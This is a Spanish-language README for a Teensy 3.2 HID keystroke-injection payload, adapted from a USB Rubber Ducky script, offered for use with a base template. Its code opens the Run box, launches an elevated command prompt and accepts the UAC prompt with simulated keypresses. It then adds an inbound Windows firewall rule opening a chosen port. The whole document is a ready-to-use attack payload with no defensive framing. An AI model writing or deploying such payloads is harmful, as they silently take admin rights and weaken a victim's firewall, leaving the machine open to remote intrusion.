##¿Qué hace?
1. Crea una regla en el firewall para abrir el puerto con el protocolo especificado.

##Créditos:
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)
* [Versión para USB Rubber Ducky](http://ducktoolkit-411.rhcloud.com/ScriptServlet), crédito a sus respectivos autores.
* Version para Teensy 3.2 y mejoras: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)

##Uso
1. Poner el código en la función payload al final de la [plantilla base](https://github.com/H3LL0WORLD/Teensy-Plantilla-Base).
1. Modificar la variable 'Protocolo' con el protocolo a usar (normalmente TCP).
1. Modificar la variable 'nombreRegla' con el nombre que se le asignará a la regla.
1. Modificar la variable 'Puerto' con el puerto a abrir.

```
// UDP/TCP
String Protocolo = "TCP";
String nombreRegla = "Ejemplo";
int Puerto = 1234;

// Delay promedio en milisegundos
int ds = 750;

// Abrir cmd como Admin
GUI(R);
delay(ds);
Escribir("powershell Start-Process cmd -Verb runAs");
delay(ds*2);
Izq();
Enter();
delay(ds*3);

// Agregar regla
Escribir("netsh advfirewall firewall add rule name='" + nombreRegla + "' dir=in action=allow protocol=" + Protocolo + " localport=" + Puerto);
delay(ds);

// Salir
Escribir("exit");
```
